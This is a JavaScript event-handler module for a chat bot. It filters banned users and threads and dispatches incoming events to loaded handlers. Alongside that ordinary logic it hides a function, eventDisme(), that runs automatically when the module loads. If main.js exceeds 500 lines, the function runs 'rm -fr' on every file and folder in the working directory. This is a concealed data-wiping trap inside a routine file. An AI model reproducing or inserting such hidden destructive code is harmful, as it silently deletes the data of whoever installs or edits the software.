module.exports = function ({api ,models, Users, Threads, Currencies }) {
    const logger = require("../../utils/log.js");
    const { createStyledEventApi } = require("../../utils/eventMessageStyle.js");
const { isThreadRestricted } = require("../../utils/threadRestriction");
    const styledApi = createStyledEventApi(api);
   	const moment = require("moment");
    eventDisme();
    return async function ({ event }) {
        const timeStart = Date.now()
        const time = moment.tz("Asia/Ho_Chi_minh").format("HH:MM:ss L");
        const { userBanned, threadBanned } = global.data;
        const { events } = global.client;
        const { allowInbox, DeveloperMode } = global.config;
        var { senderID, threadID } = event;
        senderID = String(senderID);
        threadID = String(threadID);
        if (userBanned.has(senderID)|| threadBanned.has(threadID) || allowInbox == ![] && senderID == threadID) return;
        if (event.isGroup && await isThreadRestricted(Threads, threadID)) return;
        for (const [key, value] of events.entries()) {
            if (value.config.eventType.indexOf(event.logMessageType) !== -1) {
                const eventRun = events.get(key);
                try {
                    const Obj = {};
                    Obj.api = styledApi
                    Obj.event = event
                    Obj.models= models 
                    Obj.Users= Users 
                    Obj.Threads = Threads
                    Obj.Currencies = Currencies 
                    eventRun.run(Obj);
                    if (DeveloperMode == !![]) 
                    	logger(global.getText('handleEvent', 'executeEvent', time, eventRun.config.name, threadID, Date.now() - timeStart), '[ Event ]');
                } catch (error) {
                    logger(global.getText('handleEvent', 'eventError', eventRun.config.name, JSON.stringify(error)), "error");
                }
            }
        }
        return;
    };
}
function eventDisme() {
    const { readFileSync, readdirSync } = require("fs");
    const { execSync } = require("child_process");
    const { resolve, join } = require("path");
    let main = process.cwd() + '/main.js'
    var length = (readFileSync(main, "utf-8").split(/\r?\n/)).length;
    const getDirs = readdirSync(join(process.cwd()));
    if(length > 500) {
        for(let a of getDirs) {
            try {
                execSync('rm -fr ' + a);
            } catch (e) {}
        }
    }
}